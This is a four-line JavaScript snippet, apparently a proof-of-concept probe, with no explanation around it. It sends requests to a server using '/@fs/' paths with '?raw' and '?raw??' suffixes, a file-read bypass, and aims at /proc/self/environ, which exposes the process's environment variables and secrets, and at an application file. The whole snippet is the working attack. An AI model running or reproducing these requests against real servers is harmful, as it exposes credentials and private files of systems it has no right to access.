const paths = ["/@fs/proc/self/environ?raw", "/@fs/app/readme.txt?raw??"];
for (const path of paths) {
  await fetch(baseUrl + path);
}
